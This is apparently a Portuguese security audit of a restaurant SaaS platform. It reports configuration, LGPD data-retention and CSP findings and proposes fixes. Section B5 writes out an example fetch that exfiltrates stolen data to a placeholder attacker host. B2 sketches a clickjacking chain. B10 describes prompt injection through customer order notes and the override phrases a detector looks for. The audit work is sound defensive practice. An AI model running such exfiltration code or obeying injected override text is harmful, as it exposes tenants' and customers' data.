# Fase 2 — Segurança: injeção, dados e configuração

> Somente leitura. Nenhuma correção aplicada.
> Base: `auditoria/00-mapa.md` + `auditoria/01-authz.md`.
> Saída do `pnpm audit` preservada em `auditoria/deps.json`.

## Veredito de abertura

**A superfície de injeção deste sistema é notavelmente pequena — em vários pontos, zero.**

Resultados que precisam ser ditos com clareza porque são incomuns:

| Vetor clássico | Resultado |
|---|---|
| SQL injection | **Nenhuma.** 110 usos de raw SQL, todos via `Prisma.sql` (parametrizado). Os 5 `$queryRawUnsafe` interpolam apenas identificadores de uma política estática, validados por regex |
| XSS | **Nenhum sink.** Zero `dangerouslySetInnerHTML`, zero `innerHTML` em 109 mil linhas de TSX |
| Command injection | **Nenhuma.** Zero `child_process`, zero `eval()` de JavaScript |
| Path traversal | **Nenhuma rota de arquivo.** Sem `sendFile`, sem `download`, sem upload |
| XXE | **Sem parser XML** no repositório |
| SSRF | **Defesa exemplar** — melhor que a maioria dos sistemas em produção (§3) |
| Mass assignment | **Fechado por construção** — `ValidationPipe` global com `forbidNonWhitelisted` |
| Deserialização insegura | Nenhuma. Só `JSON.parse` sobre corpos já validados |

Os achados desta fase estão em **configuração** e **governança de dados**, não em injeção. Dois
merecem atenção imediata: a retenção de dados pessoais que o documento LGPD promete **não está
implementada**, e o **frontend não tem cabeçalhos de segurança** (a API tem; a origem onde o usuário
realmente está, não).

---

## Sumário por severidade

| ID | Severidade | Título |
|---|---|---|
| B1 | 🟠 Alto | Retenção LGPD de dados pessoais documentada mas não implementada; sem fluxo de direitos do titular |
| B2 | 🟠 Alto | Frontend servido sem cabeçalhos de segurança — sem proteção contra clickjacking, sem HSTS |
| B3 | 🟡 Médio | PII de clientes armazenada sem criptografia em repouso (só o segredo TOTP é cifrado) |
| B4 | 🟡 Médio | `overrides` do pnpm pinam versões que se tornaram vulneráveis e agora **impedem** a correção |
| B5 | 🟡 Médio | CSP do frontend com `connect-src https:` e `img-src https:` — zero proteção contra exfiltração |
| B6 | 🟡 Médio | `script-src` permite CDN de terceiro (`api.mapbox.com`) sem SRI |
| B7 | 🟡 Médio | Redação de PII para o LLM é baseada em regex e falha para nomes/endereços em texto livre |
| B8 | 🟡 Médio | `CORS_ORIGIN` tem default `http://localhost:5173` **em produção** |
| B9 | 🔵 Baixo | 9 vulnerabilidades de dependência (5 altas) — nenhuma no caminho de runtime de produção |
| B10 | 🔵 Baixo | Detector de prompt injection é uma denylist de 6 regexes que falha aberto |
| B11 | 🔵 Baixo | E-mail em texto claro nos logs de aplicação em falha de login |
| B12 | 🔵 Baixo | Dois segredos de desenvolvimento versionados no repositório |
| B13 | 🔵 Baixo | 4,2 MB de logs de boot no diretório de trabalho |
| B14 | 🔵 Baixo | Faixa `192.0.0.0/16` bloqueada em excesso e ramo morto no filtro SSRF |

---

# 🟠 Alto

## B1 — Retenção LGPD de dados pessoais documentada, não implementada

**Evidência**

[docs/lgpd-baseline-operacional.md](restaurant-os/docs/lgpd-baseline-operacional.md) declara um
inventário com retenções específicas:

| Categoria (documento) | Retenção prometida |
|---|---|
| cliente (nome, telefone, e-mail, nascimento, preferências) | 24 meses após última interação |
| notas de cliente (texto livre) | "no máximo ciclo do cliente" |
| reserva/espera (nome, telefone, observações) | 12 meses após encerramento |
| entregador (nome, telefone, placa, **documento**) | vínculo + prazo legal |
| delivery (cliente, telefone, **endereço, coordenadas**) | endereço/coordenada exatos por **90 dias** |

A retenção **implementada** ([retention-policy.ts](restaurant-os/services/api/src/data-retention/retention-policy.ts))
cobre **26 tabelas**, e nenhuma delas é uma tabela de dados pessoais:

```
AiPromptLog, AiInsight, AiForecast, AiRecommendation, AiActionExecution, AiDecisionLog,
AiFeedback, AuditLog, EventStoreEntry, InboxMessage, OperationalMetricSnapshot, OutboxEvent,
IdempotencyKey, KafkaInboxAttempt, IntegrationExternalRecord, IntegrationSyncRun,
IntegrationWebhookReceipt, IntegrationReconciliationAssessment, IntegrationReconciliationIssue,
IntegrationMapping, TenantSubscription, BillingInvoice, BillingPayment, BillingEventReceipt,
UsageEvent, UsageReservation
```

**Ausentes**: `Customer`, `CustomerNote`, `Reservation`, `WaitlistEntry`, `Courier`, `DeliveryOrder`.

E não existe fluxo de direitos do titular. Busca por `lgpd|anonymi|anonimiz|dsar|data-subject|
erasure|forget` em todos os controllers e services: **zero resultados**. Nenhuma das 356 rotas
implementa exportação, correção, anonimização ou exclusão a pedido do titular. A retenção que existe
é **somente CLI** (`pnpm retention`), sem job agendado — não está entre as 11 definições em
[background-jobs.types.ts](restaurant-os/services/api/src/background-jobs/background-jobs.types.ts).

**Cadeia de consequência (sem exploit — é risco jurídico e de exposição)**
1. `DeliveryOrder` acumula `customerName`, `phone`, `addressLine`, `latitude`, `longitude`
   indefinidamente. O documento promete 90 dias para coordenadas exatas.
2. Após 2 anos de operação, o banco contém o **histórico de endereços residenciais georreferenciados**
   de todos os clientes de delivery de todos os restaurantes da plataforma.
3. Qualquer incidente que atinja o banco (ou a query cross-tenant de **A1** da Fase 1) expõe um
   conjunto de dados muito maior — e muito mais sensível — do que o necessário para operar.
4. Um pedido de exclusão de titular (art. 18 LGPD) não tem caminho técnico: não há endpoint, não há
   função de anonimização, e apagar `Customer` diretamente colide com `onDelete: SetNull` em
   `Reservation`/`WaitlistEntry` e com o histórico financeiro em `TableSession`.
5. O documento afirma "requer validação do responsável de privacidade/jurídico antes de produção" —
   mas o sistema já está deployado (7 serviços Railway). A distância entre o documento e o código é o
   achado.

**Correção sugerida**
1. Estender `RETENTION_RESOURCES` com as 6 tabelas de PII, respeitando o prazo declarado. Para
   `DeliveryOrder`, minimização em duas fases: zerar `latitude`/`longitude`/`addressLine` em 90 dias,
   manter o agregado para reconciliação.
2. Registrar a retenção como job agendado (lane `analytics`), não CLI manual.
3. Implementar `POST /api/customers/:id/anonymize` (com `StepUpGuard` e auditoria) que substitui PII
   por pseudônimos estáveis preservando integridade referencial e histórico financeiro — o
   `aiPseudonym()` de [ai-privacy.ts:29-37](restaurant-os/services/api/src/core-ai/common/ai-privacy.ts)
   já é exatamente a primitiva necessária.
4. `GET /api/customers/:id/export` para o direito de portabilidade.

## B2 — Frontend servido sem cabeçalhos de segurança

**Evidência**
- A API é bem protegida: `helmet` com HSTS 1 ano + `includeSubDomains`, CSP com
  `frame-ancestors 'none'`, `referrerPolicy: no-referrer`
  ([api.bootstrap.ts:67-90](restaurant-os/services/api/src/api.bootstrap.ts)).
- O **frontend** não tem nada equivalente. [deploy/railway/web/railway.json](restaurant-os/deploy/railway/web/railway.json)
  só define build e healthcheck. Não existe `_headers`, `serve.json`, `nginx.conf` nem `Caddyfile`
  em `apps/web/`.
- A única proteção do frontend é a CSP injetada em `<meta>` no build
  ([vite.config.ts:57-68](restaurant-os/apps/web/vite.config.ts)) e
  `<meta name="referrer" content="no-referrer">` ([index.html:5](restaurant-os/apps/web/index.html)).

**O ponto que importa**: `frame-ancestors` **não funciona em `<meta>`** — a diretiva é ignorada por
especificação quando entregue via meta tag. E a CSP do frontend não a declara de qualquer forma
([vite.config.ts:30-51](restaurant-os/apps/web/vite.config.ts) — a lista tem `object-src`,
`base-uri`, `form-action`, mas **não** `frame-ancestors`). Portanto:

| Cabeçalho | API | Frontend |
|---|---|---|
| `Strict-Transport-Security` | ✅ 1 ano + subdomínios | ❌ ausente |
| `X-Frame-Options` / `frame-ancestors` | ✅ `'none'` | ❌ **ausente** |
| `X-Content-Type-Options: nosniff` | ✅ (helmet) | ❌ ausente |
| `Permissions-Policy` | ❌ (helmet não inclui por default) | ❌ ausente |
| `Referrer-Policy` | ✅ `no-referrer` | ✅ via meta |
| CSP | ✅ header | ⚠️ via meta (sem `frame-ancestors`, sem `report-to`) |

**Cadeia de ataque concreta**
1. O frontend pode ser embutido em `<iframe>` por qualquer site.
2. Cookies de sessão são `SameSite=None` por padrão em produção (**A8** da Fase 1) — ou seja,
   **são enviados dentro do iframe cross-site**.
3. Atacante monta uma página de sobreposição (UI redress): iframe do dashboard com opacidade baixa,
   posicionado para que o botão "Cancelar pedido", "Aplicar desconto" ou "Fechar caixa" fique sob um
   botão isca visível.
4. O gerente, autenticado, clica no que parece um botão inofensivo e executa a ação real no seu
   próprio restaurante. O CSRF guard não impede: a requisição parte da origem legítima do frontend,
   com o token CSRF legítimo.
5. Ausência de HSTS no frontend adiciona uma janela de downgrade para HTTPS na primeira visita, antes
   de qualquer redirect.

O sistema tem `StepUpGuard` (MFA) nas rotas mais críticas, o que limita o dano — mas as ações
operacionais do dia a dia (cancelar item, desconto, mudar status de mesa) não exigem step-up.

**Correção sugerida**
Servir o frontend com cabeçalhos explícitos. Como o Railpack serve estático, a via mais direta é um
servidor mínimo (`serve`/`fastify-static`/Caddy) com:
```
Strict-Transport-Security: max-age=31536000; includeSubDomains
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: no-referrer
Permissions-Policy: camera=(), microphone=(), geolocation=(self)
Content-Security-Policy: <a CSP atual> ; frame-ancestors 'none'
```
E estender `scripts/check-web-security-baseline.mjs` para exigir `frame-ancestors` — o gate hoje
verifica 5 diretivas e não inclui essa.

---

# 🟡 Médio

## B3 — PII de clientes sem criptografia em repouso

**Evidência** Levantamento no [schema.prisma](restaurant-os/services/api/prisma/schema.prisma):

| Modelo | Campos pessoais em texto claro | Linha |
|---|---|---|
| `Customer` | `name`, `phone`, `email`, `birthDate` (+ `@@index([phone])`, `@@index([email])`) | 1073-1096 |
| `CustomerNote` | `note` (texto livre — o documento LGPD classifica como potencialmente sensível) | 1099 |
| `Reservation` | `name`, `phone` | 1115-1122 |
| `WaitlistEntry` | `name`, `phone` | 1142-1148 |
| `Courier` | `name`, `phone`, `plate`, **`document`** | 1187-1195 |
| `DeliveryOrder` | `customerName`, `phone`, `addressLine`, `latitude`, `longitude` | 1210-1220 |
| `User` | `name`, `email` | 684-689 |

A única criptografia de dados em repouso é o segredo TOTP:
[mfa-crypto.service.ts](restaurant-os/services/api/src/auth/mfa-crypto.service.ts) usa **AES-256-GCM
com AAD (`userId` + versão de chave) e chave versionada com rotação** — implementação exemplar. Os
arquivos de arquivamento da retenção também são cifrados (`EncryptedRetentionArchiveWriter`).

**Impacto concreto se explorado**
Um dump do banco (backup vazado, credencial de leitura comprometida, acesso de suporte do provedor)
entrega diretamente: nome + telefone + e-mail + data de nascimento + histórico de consumo de todos os
clientes, mais o **documento (CPF) dos entregadores** e o endereço georreferenciado de cada entrega.
A senha estaria protegida (Argon2id) e o TOTP também (AES-GCM) — mas a PII dos titulares, não.

Nuance honesta: criptografia a nível de coluna tem custo real. `phone` e `email` são indexados
(`@@index`) e usados em busca de duplicidade
([customers.service.ts:131-132](restaurant-os/services/api/src/customers/customers.service.ts)) —
cifrar quebraria isso sem um índice de hash cego. **Não recomendo cifrar tudo.**

**Correção sugerida, em ordem de custo/benefício**
1. **Cifrar em repouso no nível do storage** (Postgres com encryption-at-rest do provedor + backups
   cifrados). Cobre o cenário de dump com custo zero de aplicação. Verificar se a Railway já provê.
2. **Cifrar seletivamente os campos de maior sensibilidade e menor uso em query**:
   `Courier.document` (CPF, nunca é filtro), `CustomerNote.note`, `DeliveryOrder.addressLine`.
   Reutilizar o padrão de `MfaCryptoService`, que já existe e é bom.
3. Para `phone`/`email`, manter em claro mas adicionar coluna de hash cego se algum dia forem
   cifrados.

## B4 — `overrides` do pnpm pinam versões que se tornaram vulneráveis

**Evidência** — este é o achado mais acionável desta fase.

[pnpm-workspace.yaml](restaurant-os/pnpm-workspace.yaml) contém um bloco `overrides` claramente
criado para forçar correções de CVE transitivas. Duas dessas linhas hoje fazem o oposto: **fixam a
versão vulnerável e bloqueiam a correção.**

| Override no repositório | Advisory (`auditoria/deps.json`) | Situação |
|---|---|---|
| `js-yaml: 5.2.1` | GHSA-pm4m-ph32-ghv5 — **HIGH**, vulnerável `>=5.0.0 <=5.2.1`, corrigido `>=5.2.2` | O pin é **exatamente o teto vulnerável** |
| `brace-expansion@5.0.6: 5.0.7` | GHSA-mh99-v99m-4gvg — **HIGH**, vulnerável `<=5.0.7`, corrigido `>=5.0.8` | O pin é **exatamente o teto vulnerável** |

**Impacto concreto**
Enquanto os overrides existirem com esses valores, `pnpm update` **não** corrige — o resolver honra o
pin. O mecanismo que foi construído para proteger passou a ser o obstáculo. Pior: é silencioso. O
`pnpm audit` reporta HIGH, alguém roda `pnpm update`, nada muda, e a conclusão natural ("é
transitivo, não tem correção") está errada.

Ambos os pacotes estão em caminho de build/tooling (`@nestjs/swagger`, `eslintrc`, `minimatch` do
eslint), não no runtime de produção — por isso a severidade **real** é Médio, não Alto. Mas a
**correção é de um minuto** e remove 2 dos 5 HIGH.

**Correção sugerida** Bumpar os pins: `js-yaml: 5.2.2`, `brace-expansion@5.0.6: 5.0.8`. Depois
revisar os outros overrides pelo mesmo critério (`@hono/node-server`, `body-parser`, `esbuild`,
`form-data`, `fast-uri`, `hono`, `multer`, `ws`) — um override é dívida com data de validade e
precisa de revisão periódica, não pode ser "set and forget".

## B5 — CSP do frontend não protege contra exfiltração

**Evidência** [vite.config.ts:13-51](restaurant-os/apps/web/vite.config.ts):
```ts
const out = new Set<string>(["'self'", 'https:', 'wss:']);   // connect-src
...
"img-src 'self' data: blob: https:",
```
`connect-src` inclui os curingas `https:` e `wss:`; `img-src` inclui `https:`.

**Impacto concreto se explorado**
A parte forte da CSP funciona: `script-src` sem `'unsafe-inline'`/`'unsafe-eval'` é a barreira
principal contra execução de XSS, e o CI a verifica. Mas a segunda função da CSP — **limitar para
onde os dados podem ir se a execução acontecer** — está desabilitada. Com `connect-src https:`,
qualquer código que execute na página pode `fetch('https://coletor-do-atacante/', {method:'POST',
body: dadosRoubados})`. Com `img-src https:`, o mesmo via beacon de imagem, que nem precisa de CORS.

Isso importa mais aqui do que no caso geral porque **existe um script de terceiro autorizado** (B6):
se o CDN da Mapbox for comprometido, a CSP não oferece nenhuma contenção sobre o destino dos dados.

**Correção sugerida** Substituir os curingas pelas origens reais: `connect-src 'self'
<origem-da-api> <wss-da-api> https://api.mapbox.com https://events.mapbox.com`. O código de
[connectSources()](restaurant-os/apps/web/vite.config.ts) já monta as origens de
`VITE_API_URL`/`VITE_REALTIME_URL` — basta remover `'https:'` e `'wss:'` do conjunto inicial. Para
`img-src`, se `imageUrl` de produtos precisa de host arbitrário, servir por proxy próprio ou restringir
ao bucket usado.

## B6 — `script-src` autoriza CDN de terceiro sem SRI

**Evidência** [vite.config.ts:36](restaurant-os/apps/web/vite.config.ts):
`"script-src 'self' https://api.mapbox.com"` — o mapbox-gl é carregado do CDN oficial em
[MapboxDeliveryMap.tsx](restaurant-os/apps/web/src/components/delivery/MapboxDeliveryMap.tsx).

**Impacto concreto se explorado**
Um comprometimento do CDN da Mapbox (ou um DNS/BGP hijack de `api.mapbox.com`) resulta em execução de
código arbitrário **dentro da origem do frontend**, com acesso ao DOM, ao `sessionStorage` (onde vive
o token CSRF) e à capacidade de disparar qualquer requisição autenticada — os cookies de sessão são
enviados automaticamente. Combinado com B5, exfiltração livre. SRI não é aplicável a um bundle GL
carregado dinamicamente com versionamento próprio, então a mitigação real é auto-hospedar.

**Correção sugerida** Instalar `mapbox-gl` como dependência npm e servi-lo de `'self'`, removendo
`https://api.mapbox.com` de `script-src` e `style-src`. Os tiles continuam vindo do CDN via
`connect-src`/`img-src`, o que é dado, não código.

## B7 — Redação de PII para o LLM falha para nomes e endereços em texto livre

**Evidência** [ai-privacy.ts](restaurant-os/services/api/src/core-ai/common/ai-privacy.ts) implementa
uma boa defesa em profundidade: `sanitizeAiPayload()` recursivo, `SENSITIVE_KEYS` que remove chaves
estruturadas (`customerName`, `phone`, `email`, `cpf`, `addressLine`, `latitude`…), pseudônimos
estáveis (`aiPseudonym`), e 7 padrões de redação. E-mail, telefone brasileiro, CPF, CNPJ e pares de
coordenadas são cobertos por regex sólidas.

O limite está no primeiro padrão, o de nomes de pessoa:
```ts
/\b(Cliente|cliente|Nome|nome|Contato|contato|Entregador|entregador)\s*[:=-]?\s+\p{Lu}\p{Ll}+…/gu
```
Ele só remove um nome **precedido por um rótulo**. E o de endereço exige uma palavra-chave de via
(`rua|avenida|av|alameda|travessa|estrada|rodovia`).

**Impacto concreto**
Uma nota de cliente digitada por um garçom — `"João Batista ligou reclamando do atraso, mora atrás
do posto"` — passa intacta: "João Batista" não tem rótulo antes, e "atrás do posto" não tem palavra
de via. O mesmo vale para observações de pedido, notas de reserva, e **observações de pedido vindas
do iFood** via integração. Esses campos alimentam prompts (`assistant-chat.service.ts`, 1.169 LOC) e
são enviados à API da Anthropic.

Isso contraria diretamente a regra 1 do próprio documento LGPD do projeto: *"Nunca enviar senha,
refresh token, documento de entregador, endereço completo, telefone ou e-mail ao LLM"* — e a regra 4:
*"Campo de texto livre é tratado como potencialmente sensível"*.

Registro em favor do código: o comentário na função é honesto — *"Redacao de defesa em profundidade
[…] Dados estruturados devem ser minimizados na origem; este filtro cobre PII acidental"*. O
problema é que texto livre **não** é minimizado na origem, então o filtro deixou de ser a segunda
linha e passou a ser a única.

**Correção sugerida**
Inverter a política para texto livre: em vez de redigir o que parece PII, **não enviar** campos de
texto livre ao provedor. Se o valor de produto exigir (ex.: resumir reclamações), enviar somente
depois de um passo de extração local determinístico, ou usar allowlist de campos como já é feito na
telemetria ([privacy-preserving-trace-exporter.ts](restaurant-os/services/api/src/telemetry/privacy-preserving-trace-exporter.ts),
que usa `SAFE_TRACE_ATTRIBUTES` — o padrão certo).

## B8 — `CORS_ORIGIN` com default `localhost` em produção

**Evidência** [env.schema.ts:545](restaurant-os/services/api/src/config/env.schema.ts):
```ts
CORS_ORIGIN: z.string().default('http://localhost:5173'),
```
O bloco de validação de produção ([env.schema.ts:750-777](restaurant-os/services/api/src/config/env.schema.ts))
exige comprimento mínimo dos segredos JWT, que sejam distintos, e a presença de `MFA_ENCRYPTION_KEY` —
mas **não** valida `CORS_ORIGIN`.

**Impacto concreto**
Se `CORS_ORIGIN` não for definido em produção, `http://localhost:5173` entra na allowlist de CORS
**e** na allowlist do `CsrfOriginGuard`
([csrf-origin.guard.ts:123-136](restaurant-os/services/api/src/auth/guards/csrf-origin.guard.ts)).
O sintoma imediato é o frontend real sendo bloqueado por CORS, portanto a variável provavelmente está
definida. Mas o efeito colateral é sutil: uma origem `http://` (não HTTPS) permanentemente aceita
como confiável para fins de CSRF, num sistema onde essa allowlist é a **última** defesa CSRF (A8).

**Correção sugerida** No `superRefine` de produção, rejeitar `CORS_ORIGIN` que contenha `localhost`,
`127.0.0.1` ou esquema `http:`. Mesmo tratamento para `FRONTEND_URL`.

---

# 🔵 Baixo

## B9 — Dependências: 9 vulnerabilidades, nenhuma no runtime de produção

Saída completa em [auditoria/deps.json](auditoria/deps.json). Resumo: `moderate: 4, high: 5,
critical: 0`.

| Severidade | Pacote | Advisory | Alcançável no runtime? |
|---|---|---|---|
| HIGH | `react-router` 7.17.0 | GHSA-chx6-hx7r-mcp5 — DoS por route matching ineficiente | **Não como DoS de servidor.** O app é SPA puro (sem SSR/framework mode); o matching roda no navegador do próprio usuário |
| HIGH | `react-router` | GHSA-qwww-vcr4-c8h2 — bypass de CSRF em modo RSC | **Não.** Não há RSC no projeto |
| MODERATE | `react-router` | GHSA-h8fp-f39c-q6mh — XSS em `RSCErrorHandler` | **Não.** Não há RSC |
| MODERATE | `react-router` | GHSA-337j-9hxr-rhxg — injeção de construtor em `deserializeErrors()` (hidratação SSR) | **Não.** Não há SSR |
| MODERATE | `react-router` | GHSA-wrjc-x8rr-h8h6 — open redirect via backslash em `<Link>`/`useNavigate` | **Não.** Verifiquei todos os 20+ `navigate()` de `/waiter`: todos usam template literais locais (`/tables/${table.id}`). Os únicos `window.location` são literais fixos ([App.tsx:95](restaurant-os/apps/web/src/app/App.tsx), [PlatformAccountsPage.tsx:326](restaurant-os/apps/web/src/pages/PlatformAccountsPage.tsx)). Nenhuma URL de origem externa alcança navegação |
| HIGH | `js-yaml` 5.2.1 | GHSA-pm4m-ph32-ghv5 — DoS por parsing exponencial | Build/OpenAPI apenas. Ver **B4** |
| HIGH | `postcss` ≤8.5.17 | GHSA-r28c-9q8g-f849 — path traversal via `sourceMappingURL` | Build apenas (Vite). O CI já proíbe `.map` no dist |
| HIGH | `brace-expansion` 5.0.7 | GHSA-mh99-v99m-4gvg — DoS/OOM | Lint apenas (minimatch/eslint). Ver **B4** |
| MODERATE | `valibot` ≤1.4.1 | GHSA-5qjj-4xww-7phc | Dentro de `@prisma/dev` — devDependency |

**Observação que vale mais que a lista**: 3 dos 9 advisories entram no lockfile por causa de
`apps/admin` e `apps/bar` — os dois scaffolds Vite vazios identificados em **Z1** da Fase 0. Remover
esses dois pacotes reduz a superfície de dependências, o tempo de `pnpm install` e o ruído do audit,
sem tocar em uma linha de código de produto.

**Correção sugerida** `react-router-dom` para ≥7.18.0 (mesma major, sem breaking change esperado);
overrides de B4; remover `apps/admin` e `apps/bar`.

## B10 — Detector de prompt injection é denylist estreita que falha aberto

**Evidência** [truth-guard.ts:68-80](restaurant-os/services/api/src/core-ai/guard/truth-guard.ts) —
`PROMPT_INJECTION_MARKERS` tem **6 regexes**, com o comentário explícito *"O conjunto é
deliberadamente estreito para não classificar linguagem operacional comum como ataque"*. Cobre duas
variantes em português de "ignore as instruções anteriores", "system/developer prompt", "revele o
segredo/token/prompt/chave", "execute a ferramenta", e tags `<system>`.

Texto não confiável entra por: `CustomerNote.note`, observações de pedido, notas de reserva,
`WaitlistEntry` e — o mais exposto — **observações de pedido vindas do iFood** pela integração
([ifood.adapter.ts](restaurant-os/services/api/src/integrations/adapters/ifood.adapter.ts)), isto é,
texto digitado por um consumidor final anônimo.

**Por que isto é Baixo e não Alto — a arquitetura contém o dano**
O que a IA pode fazer é limitado por código determinístico, não pela sua própria saída:
- **Catálogo fechado de 5 ações** ([action.service.ts:82-102](restaurant-os/services/api/src/core-ai/actions/action.service.ts)):
  `table.request_bill`, `table.mark_clean`, `kitchen.prioritize_ticket`, `menu.pause_item`,
  `inventory.create_purchase_draft`. Nada financeiro, nada destrutivo, nada de usuários/permissões.
- Cada ação exige uma **permissão RBAC** própria (`bill.request_payment`, `table.manage`, …).
- O mapeamento evidência→ação é **determinístico em código**
  ([actionKeyForKind()](restaurant-os/services/api/src/core-ai/actions/action.service.ts)), não
  escolhido pelo LLM; e o alvo precisa casar com um prefixo obrigatório de ref (`table:`,
  `deadline:`, `menu:`).
- A saída do LLM é validada contra o catálogo antes de qualquer execução
  ([action.service.ts:891](restaurant-os/services/api/src/core-ai/actions/action.service.ts):
  `!Object.prototype.hasOwnProperty.call(ACTION_CATALOG, raw.actionKey)`).
- Autopilot tem **kill-switch global com default OFF** e fail-safe
  ([autopilot.service.ts:83-92](restaurant-os/services/api/src/core-ai/actions/autopilot.service.ts)).
- `guardStatements()` recusa qualquer afirmação sem evidência citada e válida.

Portanto o pior caso de uma injeção bem-sucedida não é execução arbitrária — é **influenciar qual das
5 ações de baixo risco é sugerida** para uma evidência, ou poluir um texto exibido ao operador. Isso
é um desenho de blast radius que merece registro: é melhor do que a maioria dos produtos com IA
agêntica em produção hoje.

**Correção sugerida** Manter a arquitetura (é a defesa que importa) e tratar a denylist como
telemetria, não como controle: contar e alertar em `containsPromptInjectionMarker`, e marcar a
evidência como "não-confiável" por **origem** (todo texto livre de terceiro) em vez de por conteúdo.

## B11 — E-mail em texto claro nos logs de aplicação
[auth.service.ts:53-55](restaurant-os/services/api/src/auth/auth.service.ts):
```ts
this.logger.warn(`Login falhou (${reason}) para "${email}" de ${ip ?? '?'}`);
```
Contraponto: o log de acesso HTTP é exemplar — só rota, status, duração e ids, sem body/headers/query
([http-observability.interceptor.ts:136-166](restaurant-os/services/api/src/observability/http-observability.interceptor.ts)) —
e o exportador de traces usa allowlist estrita de atributos. Este é o único ponto onde PII entra no
log. É defensável para forense de segurança, mas põe e-mails em um destino de log que normalmente tem
retenção e controle de acesso diferentes do banco. **Correção**: logar um hash truncado do e-mail no
log de aplicação e manter o valor real apenas no `AuditLog` (que já é escrito, tem tenant e
retenção definida).

## B12 — Segredos de desenvolvimento versionados
`git ls-files` confirma dois arquivos rastreados:
- [deploy/observability/secrets/metrics-token.dev](restaurant-os/deploy/observability/secrets/metrics-token.dev) →
  `mawall-local-metrics-token-2026-not-for-shared-use`
- [deploy/observability/secrets/grafana-admin-password.dev](restaurant-os/deploy/observability/secrets/grafana-admin-password.dev) →
  `mawall-local-grafana-2026-change-before-shared-use`

Ambos autodocumentados como locais, e todas as portas do compose de observabilidade estão presas a
`127.0.0.1` ([compose.yml](restaurant-os/deploy/observability/compose.yml), 6 serviços verificados).
Risco real: se alguém subir a stack em um host compartilhado sem trocar, o Grafana admin é público.
**Correção**: gerar no primeiro `up` em vez de versionar, ou renomear para `.dev.example`.

Confirmado por varredura completa: **nenhum `.env` foi versionado em nenhum commit da história**
(`git log --all --diff-filter=A`), nenhuma chave privada, nenhum JWT literal, e `git log -p -S"password"`
retorna apenas strings de i18n e chaves de fixture.

## B13 — 4,2 MB de logs de boot no diretório de trabalho
24 arquivos `api-boot*.log`, `api-dev-3333.log` (3 MB), `web-*.log` etc. na raiz e em
`restaurant-os/`. Gitignorados (`*.log`) e não rastreados. Varri todos por segredos e PII com padrões
para `JWT_*SECRET`, `DATABASE_URL`, `REDIS_URL`, `MFA_ENCRYPTION_KEY`, `SECRETS_MASTER_KEY`,
`METRICS_TOKEN`, `ANTHROPIC_API_KEY` e por e-mails: **nenhum resultado** — são só logs de boot do
Nest. Puro ruído. **Correção**: apagar e direcionar logs de dev para o diretório temporário.

## B14 — Detalhes do filtro SSRF
[webhook-url.policy.ts:57-76](restaurant-os/services/api/src/webhooks/webhook-url.policy.ts):
- Linha 69 `(a === 192 && b === 0)` bloqueia **192.0.0.0/16** inteiro; a intenção provável era
  `192.0.0.0/24` (IETF) + `192.0.2.0/24` (TEST-NET-1). Bloqueia em excesso — inofensivo, mas
  impreciso.
- Consequência: a linha 71 `(a === 192 && b === 0 && parts[2] === 2)` é **ramo morto**, já coberto
  pela 69.

Sem impacto de segurança (erra para o lado seguro). Registrado para não passar por engano numa
futura refatoração que "limpe" a linha 69.

---

# Anexo: o que foi verificado e está correto

## Injeção SQL — nenhuma
- **110 chamadas** de `$queryRaw`/`$executeRaw` em `services/api/src`. Verifiquei a forma de
  invocação de todas: **todas** passam `Prisma.sql\`...\`` como argumento, isto é, template tag
  parametrizada. Zero chamadas com string concatenada. Amostras conferidas em
  [billing.service.ts:45](restaurant-os/services/api/src/commercial/billing.service.ts),
  [idempotency.service.ts:122](restaurant-os/services/api/src/domain-events/idempotency.service.ts),
  [background-job-watermark.service.ts:55](restaurant-os/services/api/src/background-jobs/background-job-watermark.service.ts).
- **5 `$queryRawUnsafe`**, todos em [retention.service.ts](restaurant-os/services/api/src/data-retention/retention.service.ts).
  Auditados linha a linha:
  - o que é interpolado são **identificadores de tabela/coluna** e **predicados**, todos provenientes
    de `RETENTION_RESOURCES` — uma constante estática em
    [retention-policy.ts](restaurant-os/services/api/src/data-retention/retention-policy.ts);
  - identificadores passam por `quoteIdentifier()`, que exige `/^[A-Za-z][A-Za-z0-9_]*$/` e
    **lança** se não casar ([retention.service.ts:901-906](restaurant-os/services/api/src/data-retention/retention.service.ts));
  - `extraPredicate` é validado por `SAFE_PREDICATE`
    ([retention-policy.ts:425-426](restaurant-os/services/api/src/data-retention/retention-policy.ts));
  - **todo** valor derivado de entrada vai por placeholder `$1..$6` (`tenantId`, `branchId`, `cutoff`,
    cursor, limite).
- Nenhum `whereRaw`, nenhum `Prisma.raw` com dado de usuário.

## XSS — nenhum sink no frontend
Busca por `dangerouslySetInnerHTML|innerHTML` em **todo** `apps/web/src` (109.277 linhas de TS/TSX):
**zero resultados**. Não há `v-html`, `|safe` ou `{{{ }}}` (não é Vue/template engine). O React
escapa por padrão e não há escape hatch em uso. Combinado com `script-src` sem `unsafe-inline`/`eval`
(verificado no CI), a postura de XSS é forte.

## Command injection / deserialização — nenhuma
Sem `child_process`, `execSync`, `spawnSync`. Sem `eval()`/`new Function()` de JavaScript. Os
resultados de `.eval(` são **Redis Lua** (`background-jobs.service.ts`, `redis-throttler.storage.ts`,
`redis-ops.ts`) — scripts Lua literais no código, com valores passados por `KEYS`/`ARGV`, o que é o
uso correto e seguro. Os demais são `RegExp.prototype.exec`. Nenhum `node-serialize`, `pickle`,
`unserialize`. Nenhum parser XML → **XXE impossível**.

## Path traversal e upload — sem superfície
Nenhuma rota serve arquivos: sem `sendFile`, sem `res.download`, sem `express.static` na API.
Nenhuma rota de upload — `multer` só existe como *override* transitivo, não como dependência direta.
Todo I/O de arquivo está em CLIs não expostos por HTTP: arquivamento da retenção
([retention-archive.ts](restaurant-os/services/api/src/data-retention/retention-archive.ts), com
`resolve()` sobre caminho de operador), datasets de eval, e leitura do contrato de isolamento no
boot.

## SSRF — defesa exemplar
A entrega de webhooks é o único ponto onde a URL de destino vem do usuário, e é tratada melhor do que
o padrão da indústria. [webhook-url.policy.ts](restaurant-os/services/api/src/webhooks/webhook-url.policy.ts) +
[webhook-http.client.ts](restaurant-os/services/api/src/webhooks/webhook-http.client.ts):

| Controle | Implementação |
|---|---|
| HTTPS obrigatório | `url.protocol !== 'https:'` → rejeita |
| Sem credenciais/query/fragmento na URL | `url.username \|\| url.password \|\| url.hash \|\| url.search` → rejeita |
| Porta fixa 443 | rejeita outras; e o `request()` força `port: 443` |
| IP literal privado/reservado | `isPrivateOrReservedAddress` cobre 0/8, 10/8, 127/8, 100.64/10, 169.254/16, 172.16/12, 192.168/16, 198.18/15, TEST-NETs, multicast |
